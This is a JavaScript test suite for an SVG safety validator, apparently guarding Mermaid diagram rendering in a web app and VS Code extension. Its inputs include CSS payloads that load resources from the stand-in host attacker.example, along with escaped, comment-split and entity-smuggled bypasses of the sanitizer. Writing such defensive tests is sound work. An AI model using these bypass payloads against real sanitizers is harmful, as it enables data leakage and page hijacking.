import assert from "node:assert/strict";
import { readFile } from "node:fs/promises";
import { test } from "node:test";
import ts from "typescript";

import {
  assertGeneratedSvgSafetyPolicyCurrent,
  canonicalSvgSafetyPolicyPath,
} from "../../../scripts/svg-safety-policy.mjs";

const policySource = await readFile(canonicalSvgSafetyPolicyPath, "utf8");
const policyModule = ts.transpileModule(policySource, {
  compilerOptions: { module: ts.ModuleKind.ESNext, target: ts.ScriptTarget.ES2020 },
}).outputText;
const { assertSelfContainedSvgWithMessagePrefix, assertNavigableSvgWithMessagePrefix } =
  await import(`data:text/javascript;base64,${Buffer.from(policyModule).toString("base64")}`);
const validators = [assertSelfContainedSvgWithMessagePrefix, assertNavigableSvgWithMessagePrefix];

test("VS Code SVG safety policy is generated from the Web canonical policy", async () => {
  await assertGeneratedSvgSafetyPolicyCurrent();
});

test("foreignObject admits list labels with inert attributes", () => {
  const label = (content) => `<svg><foreignObject>${content}</foreignObject></svg>`;
  for (const validate of validators) {
    assert.doesNotThrow(() => validate(label('<ul class="label"><li>One<ol start="2"><li>Two</li></ol></li></ul>'), "test"));
    for (const tag of ["ul", "ol", "li"]) {
      assert.throws(() => validate(label(`<${tag} tabindex="0">One</${tag}>`), "test"), /interactive foreignObject attributes/);
    }
  }
});

test("viewport offsets are checked on the element or with overlapping CSS selectors", () => {
  const accepted = [
    '<svg><g style="position:absolute"/><g style="position:relative;top:2px"/></svg>',
    '<svg><foreignObject><div style="position:absolute"></div><div style="position:relative;top:2px"></div></foreignObject></svg>',
    '<svg><style>#a{position:absolute}@media all{#b{position:relative;top:2px}}</style><g id="a"/><g id="b"/></svg>',
    '<svg><style>svg > g{position:absolute}text{position:relative;top:2px}</style><g/><text>label</text></svg>',
    '<svg><style>.tooltip{position:absolute}</style><g class="label" style="position:relative;top:2px"/></svg>',
    '<svg><g id="a" style="position:absolute"/><g id="b"/><style>#b{position:relative;top:2px}</style></svg>',
    '<svg><style>span:hover{position:absolute}div.note{position:relative;top:2px}</style></svg>',
    '<svg><style>#a:is(.one, .two), span[data-note="x,y"]{position:absolute}div#b{top:2px}</style></svg>',
  ];
  const rejected = [
    '<svg><g style="position:absolute;top:2px"/></svg>',
    '<svg><g class="tooltip active" style="top:2px"/><style>.tooltip{position:absolute}</style></svg>',
    '<svg><style>.label{position:absolute}</style><foreignObject><div class="&#108;abel" style="top:2px"></div></foreignObject></svg>',
    '<svg><style>g{position:absolute}@media all{#label{top:2px}}</style><g id="label"/></svg>',
    '<svg><style>#a,#b{position:absolute}</style><style>#b{top:2px}</style><g id="b"/></svg>',
    '<svg style="position:absolute"><g style="position:inherit;top:2px"/></svg>',
    '<svg><style>#a:is(.one, .two), span[data-note="x,y"]{position:absolute}span{top:2px}</style></svg>',
    '<svg><style>span:hover, :hover{position:absolute}div.note{top:2px}</style></svg>',
  ];
  for (const validate of validators) {
    for (const svg of accepted) assert.doesNotThrow(() => validate(svg, "test"), svg);
    for (const svg of rejected) assert.throws(() => validate(svg, "test"), /viewport-escaping CSS/, svg);
  }
});

test("CSS selector registration is shared by nested rule groups and bounded across rules", () => {
  const selectors = Array.from({ length: 192 }, (_, index) => `span.s${index}`).join(",");
  const groups = "@media all{position:absolute}".repeat(100);
  for (const validate of validators) {
    assert.doesNotThrow(() => validate(`<svg><style>${selectors}{${groups}}div{top:2px}</style></svg>`, "test"));
    assert.throws(
      () => validate('<svg><style>span{@media all{position:absolute}@supports (display:block){top:2px}}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    const manySelectors = Array.from({ length: 16_385 }, (_, index) => `.s${index}`).join(",");
    assert.throws(
      () => validate(`<svg><style>${manySelectors}{position:absolute}</style></svg>`, "test"),
      /CSS selector registration limit/,
    );
  }
});

test("SVG admission accepts shared comments and refuses divergent comment boundaries", () => {
  for (const validate of validators) {
    assert.doesNotThrow(() =>
      validate("<!-- generated > label --><svg><!-- note - ok --><text>label</text></svg><!---->", "test"),
    );
    for (const comment of ["<!--> note -->", "<!---> note -->", "<!--note--!> tail -->"]) {
      for (const svg of [`${comment}<svg/>`, `<svg>${comment}</svg>`, `<svg/>${comment}`]) {
        assert.throws(() => validate(svg, "test"), /malformed comments/);
      }
    }
  }
});

test("SVG admission refuses processing instructions and confines CDATA to SVG content", () => {
  for (const validate of validators) {
    for (const svg of ["<?note preview?><svg/>", "<svg><?note preview?></svg>", "<svg/><?note preview?>"]) {
      assert.throws(() => validate(svg, "test"), /processing instructions/);
    }

    const cdata = "<![CDATA[A < B & C > D]]>";
    assert.doesNotThrow(() => validate(`<svg><desc>${cdata}</desc><text>${cdata}</text></svg>`, "test"));
    for (const svg of [
      `${cdata}<svg/>`,
      `<s:svg xmlns:s="http://www.w3.org/2000/svg">${cdata}</s:svg>`,
      `<svg><foreignObject><div xmlns="http://www.w3.org/1999/xhtml">${cdata}</div></foreignObject></svg>`,
      `<svg><desc><a>${cdata}</a></desc></svg>`,
      `<svg><foreignObject><div/></foreignObject><text>${cdata}</text></svg>`,
    ]) {
      assert.throws(() => validate(svg, "test"), /CDATA outside/);
    }
  }
});

test("SVG admission pairs qualified style tags and still accepts HTML case fixups", () => {
  const svg = '<svg xmlns:s="http://www.w3.org/2000/svg" xmlns:t="http://www.w3.org/2000/svg">';
  for (const validate of validators) {
    assert.doesNotThrow(() => validate(`${svg}<s:style>text{fill:red}</s:style ></svg>`, "test"));
    assert.doesNotThrow(() => validate('<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:style/><s:text>qualified SVG</s:text></s:svg>', "test"));
    assert.doesNotThrow(() => validate("<SVG><style>text{fill:red}</StYlE></SVG>", "test"));
    for (const close of ["</style>", "</t:style>", "</s:stylex>"]) {
      assert.throws(() => validate(`${svg}<s:style>text{fill:red}${close}</svg>`, "test"), /style must contain text only/);
    }
    for (const unsafe of [
      '<s:svg xmlns:s="http://www.w3.org/2000/svg"><style/>svg{position:fixed}/*</s:svg>',
      '<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:foreignObject/><s:style/></s:svg>',
      '<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:desc><s:style/></s:desc></s:svg>',
      '<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:desc/><s:style/></s:svg>',
    ]) {
      assert.throws(() => validate(unsafe, "test"), /style must contain text only/, unsafe);
    }
    assert.throws(() => validate(`${svg}<s:g></g></svg>`, "test"), /malformed SVG output/);
  }
});

test("SVG admission checks the full tag name before the element allowlist", () => {
  for (const validate of validators) {
    const namespaced = '<s-v1:svg xmlns:s-v1="http://www.w3.org/2000/svg">';
    assert.doesNotThrow(() => validate(`${namespaced}<s-v1:g/></s-v1:svg>`, "test"));
    for (const name of ["1:g", "_prefix:g", "s:x:g", "s!:g"]) {
      assert.throws(() => validate(`<svg><${name}/></svg>`, "test"), /malformed SVG output/);
    }
  }
});

test("SVG CSS scanner closes comment, escape, string-url, and nested-block bypasses", () => {
  for (const validate of validators) {
    // Bypass A: `/*` inside CSS strings must never comment out trailing rules.
    assert.throws(
      () => validate('<svg><style>.a{content:"/*"}.b{background:url("https://attacker.example/leak")}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate("<svg><style>.a{content:'/*'}.b{position:fixed;inset:0}</style></svg>", "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>.a{content:"/*"}:host{color:red}</style></svg>', "test"),
      /shadow CSS/,
    );
    assert.throws(
      () => validate(String.raw`<svg><style>.a{content:"\\"/*"}.b{position:fixed}</style></svg>`, "test"),
      /malformed SVG CSS/,
    );
    assert.throws(
      () => validate(String.raw`<svg><style>.a{content:"\\\"/*"}.b{position:fixed}</style></svg>`, "test"),
      /viewport-escaping CSS/,
    );

    // Bypass B: CSS escapes must never synthesize `/*` comments or token boundaries.
    assert.throws(
      () => validate(String.raw`<svg><style>@layer \2f\2a;@import url("https://attacker.example/evil.css");</style></svg>`, "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate(String.raw`<svg><style>.a{--x:\7d;position:fixed}</style></svg>`, "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate(String.raw`<svg><style>.a{--x:\22;background:url("https://attacker.example/leak")}</style></svg>`, "test"),
      /external CSS resource/,
    );

    // Bypass C: `url(#` inside strings must not shadow real external `url(...)` calls.
    assert.throws(
      () => validate('<svg><style>.a{content:"url(#";background:url("https://attacker.example/leak")}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><text style=\'content:"url(#";background:url("https://attacker.example/leak")\'>x</text></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><rect fill=\'"url(#" url("https://attacker.example/leak")\'/></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><rect cursor=\'url(#a/*), url("https://attacker.example/cur")\'/></svg>', "test"),
      /external CSS resource/,
    );

    // Bypass D: `}` inside strings and nested blocks must not break declaration inspection.
    assert.throws(
      () => validate('<svg><style>.a{content:"}";position:fixed;inset:0;z-index:999999}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>.a{content:"}";position:absolute;inset:0}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>@media all{.ok{color:red}.evil{position:fixed;inset:0}}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>@layer base{@supports (display:block){.a{&{position:fixed;inset:0}}}}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>.a{.b{color:red}position:fixed}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>svg{position:absolute;&{inset:0}}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>svg{position:absolute}svg{top:0;left:0}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg style="inset:0"><style>svg{position:absolute}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );

    // Escaped / comment-interleaved declarations, selectors, functions, and unquoted URLs.
    assert.throws(
      () => validate(String.raw`<svg><style>.a{p\6fsition:f\69xed}</style></svg>`, "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>.a{position/*c*/:/*c*/fixed}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>.a{pos/*c*/ition:fix/*c*/ed}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>.a{position:sticky}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>.a{--p:fixed;position:var(--p)}</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>.a{fill:url(https://attacker.example/leak/*)}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><style>.a{fill:url(#a/*);background:url(https://attacker.example/leak/*)}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate(String.raw`<svg><style>.a{fill:url(\0#ok)}</style></svg>`, "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><style>.a{background:image-set("https://attacker.example/a.png" 1x)}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate(String.raw`<svg><style>.a{background:\69mage-set("https://attacker.example/a.png" 1x)}</style></svg>`, "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><style>.a{background:src("https://attacker.example/a.png")}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><style>.a{background:image("https://attacker.example/a.png")}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><style>.a{background:cross-fade(50% "https://attacker.example/a.png", transparent)}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><style>.a{background:element(#victim)}</style></svg>', "test"),
      /external CSS resource/,
    );
    assert.throws(
      () => validate('<svg><style>:is(:host){color:red}</style></svg>', "test"),
      /shadow CSS/,
    );
    assert.throws(
      () => validate('<svg><style>::/*c*/sl/*c*/otted(*){color:red}</style></svg>', "test"),
      /shadow CSS/,
    );

    // XML-vs-HTML rawtext differential smuggling inside <style>.
    assert.throws(
      () => validate('<svg><style>&#x2f;*;svg{position:fixed;inset:0}*&#x2f;</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>a{content:"x"}&quot;;svg{position:fixed}&quot;</style></svg>', "test"),
      /viewport-escaping CSS/,
    );
    assert.throws(
      () => validate('<svg><style>a{fill:url("&#35;ok")}</style></svg>', "test"),
      /character references/,
    );

    // Fail-closed on malformed CSS tokens and unbalanced delimiters.
    for (const malformed of [
      '<svg><style>/* unclosed comment</style></svg>',
      '<svg><style>.a{content:"unclosed}</style></svg>',
      "<svg><style>.a{content:'unclosed}</style></svg>",
      '<svg><style>.a{content:"bad\nstring"}</style></svg>',
      '<svg><style>.a{fill:url(/* local */ #fill)}</style></svg>',
      '<svg><style>.a{fill:url(#a b)}</style></svg>',
      '<svg><style>.a{fill:url(#a(b))}</style></svg>',
      '<svg><style>.a{fill:url("#ok" cross-origin(anonymous))}</style></svg>',
      '<svg><style>.a{color:red</style></svg>',
      '<svg><style>.a{color:red}}</style></svg>',
      '<svg><style>.a{filter:drop-shadow(0 0 2px #000}</style></svg>',
      '<svg><style>.a[data-x="1"{color:red}</style></svg>',
      '<svg><style>.a{color:red\\</style></svg>',
      '<svg><style>.a{color:red\\\n}</style></svg>',
    ]) {
      assert.throws(() => validate(malformed, "test"), /malformed SVG CSS/);
    }
    assert.throws(() => validate('<svg><rect fill="/* unclosed"/></svg>', "test"), /malformed SVG URL references/);
    assert.throws(() => validate('<svg><rect fill="url(#a"/></svg>', "test"), /malformed SVG URL references/);

    // Deeply nested blocks and long comment-bridged chains must remain iterative and linear-time.
    const deepSafe = `${"@media all{".repeat(2_000)}.a{fill:#fff}${"}".repeat(2_000)}`;
    assert.doesNotThrow(() => validate(`<svg><style>${deepSafe}</style></svg>`, "test"));
    const deepUnsafe = `${"@media all{".repeat(2_000)}.a{position:fixed}${"}".repeat(2_000)}`;
    assert.throws(() => validate(`<svg><style>${deepUnsafe}</style></svg>`, "test"), /viewport-escaping CSS/);
    const longCommentChain = `.a{font-family:${"x/*c*/".repeat(2_000)}y}`;
    assert.doesNotThrow(() => validate(`<svg><style>${longCommentChain}</style></svg>`, "test"));
  }
});

test("SVG safety closes Round 1 browser-verified position, self-closing style, entity-in-comment, entity-case, and NUL bypasses", () => {
  for (const validate of validators) {
    // P0-1 + P1-1: `position` must enforce a strict safe-keyword allowlist.
    for (const svg of [
      '<svg><style>@function --p(){result:fixed}svg{position:--p();inset:0}</style></svg>',
      '<svg style="position:--p();inset:0"><style>@function --p(){result:fixed}</style></svg>',
      '<svg><style>@function --p(){result:absolute}svg{position:--p();inset:0}</style></svg>',
      String.raw`<svg><style>@function --p(){result:fixed}svg{position:--\70();inset:0}</style></svg>`,
      '<svg><style>svg{position:-webkit-sticky;top:0}</style></svg>',
      '<svg><style>svg{position:first-valid(fixed)}</style></svg>',
      '<svg><style>svg{position:toggle(static, fixed)}</style></svg>',
      '<svg><style>svg{position:relative fixed}</style></svg>',
      '<svg><style>svg{position:relative !important extra}</style></svg>',
      '<svg><style>svg{position:absolute;position-area:center}</style></svg>',
      '<svg><style>svg{position:absolute;inset-area:span-all}</style></svg>',
    ]) {
      assert.throws(() => validate(svg, "test"), /viewport-escaping CSS/, svg);
    }

    // P0-2: Self-closing `<style/>` is forbidden outside direct SVG foreign-content context.
    for (const svg of [
      '<svg><desc><style/>svg{position:fixed}/*</desc></svg>',
      '<svg><title><style/>@import "https://attacker.example/evil.css";/*</title></svg>',
      '<svg><desc><g><style/>svg{position:fixed}/*</g></desc></svg>',
      '<svg><foreignObject><div/></foreignObject><style/>svg{position:fixed}/*</svg>',
      '<svg><desc><a/></desc><style/>svg{position:fixed}/*</svg>',
      '<svg><desc/><style/>svg{position:fixed}/*</svg>',
      '<svg><foreignObject/><style/>svg{position:fixed}/*</svg>',
    ]) {
      assert.throws(() => validate(svg, "test"), /style must contain text only/, svg);
    }
    assert.doesNotThrow(() => validate("<svg><style/></svg>", "test"));

    // P0-3: Unresolved HTML5 character references inside CSS comments and URL attributes fail closed.
    for (const svg of [
      '<svg><style>/*&ast;/svg{position:fixed}/*&ast;*/</style></svg>',
      '<svg><style>/*&ast;/@import "https://attacker.example/evil.css";/*&ast;*/</style></svg>',
      '<svg><text style="/*&ast;/position:fixed;/*&ast;*/">x</text></svg>',
      '<svg><rect fill="/*&ast;/url(https://attacker.example/leak)/*&ast;*/"/></svg>',
    ]) {
      assert.throws(() => validate(svg, "test"), /character references/, svg);
    }
    assert.doesNotThrow(() =>
      validate('<svg><style>/* a &amp; b */ text { content: "a &lt; b"; }</style></svg>', "test"),
    );

    // P0-4: Case-sensitive named character reference decoding must not over-decode `&SOL;` / `&APOS;`.
    for (const svg of [
      '<svg><text style="&SOL;*;position:fixed;*&SOL;">x</text></svg>',
      '<svg><text style="content:&APOS;;position:fixed;&APOS;">x</text></svg>',
    ]) {
      assert.throws(() => validate(svg, "test"), /character references|viewport-escaping CSS/, svg);
    }
    assert.doesNotThrow(() =>
      validate('<svg><text style=\'fill:url(&quot;#ok&quot;)\'>x</text></svg>', "test"),
    );

    // P2-1: Numeric `&#0;` / surrogates / out-of-range and raw U+0000 map to U+FFFD, never `#ok`.
    for (const svg of [
      '<svg><image href="&#0;#ok" width="10" height="10"/></svg>',
      '<svg><image href="&#x0000;#ok" width="10" height="10"/></svg>',
      '<svg><image href="&#xD800;#ok" width="10" height="10"/></svg>',
      '<svg><image href="&#x110000;#ok" width="10" height="10"/></svg>',
      '<svg><image href="\0#ok" width="10" height="10"/></svg>',
    ]) {
      assert.throws(() => validate(svg, "test"), /external resource/, svg);
    }
  }
});

test("SVG CSS scanner preserves legitimate Mermaid styles and benign string literals", () => {
  for (const validate of validators) {
    const safeStyles = [
      '/* header */ .node { font-family: "trebuchet ms", verdana; fill: #fff; stroke: #333; }',
      '.edgePath path { fill: none; marker-end: url(#arrowhead); }',
      '.edgePath path { fill: /* local */ url(#arrowhead); stroke: url("#arrowhead" /* local */); }',
      '.node { fill: url(#a/*); }',
      '.label { content: "a}b"; --position: fixed; --inset: 0; --top: 0; }',
      '.label { content: "/* not a comment"; } .label2 { content: "url(#"; fill: #123456; }',
      '.label { content: "@import \'https://example.com\'"; } .label2 { content: ":host ::slotted(*)"; }',
      '.label { content: "line1\\\nline2"; }',
      '@keyframes dash { to { stroke-dashoffset: 0; } }',
      '@media (prefers-color-scheme: dark) { .node { fill: #222; } }',
      '@supports (position: fixed) { .node { fill: #fff; } }',
      'div.mermaidTooltip { position: absolute; pointer-events: none; z-index: 100; }',
      '.badge { position: relative; top: 2px; left: 4px; }',
      '.box { position: static; } .box2 { position: relative !important; }',
    ];
    for (const css of safeStyles) {
      assert.doesNotThrow(() => validate(`<svg><style>${css}</style><text>ok</text></svg>`, "test"), css);
    }
  }
});
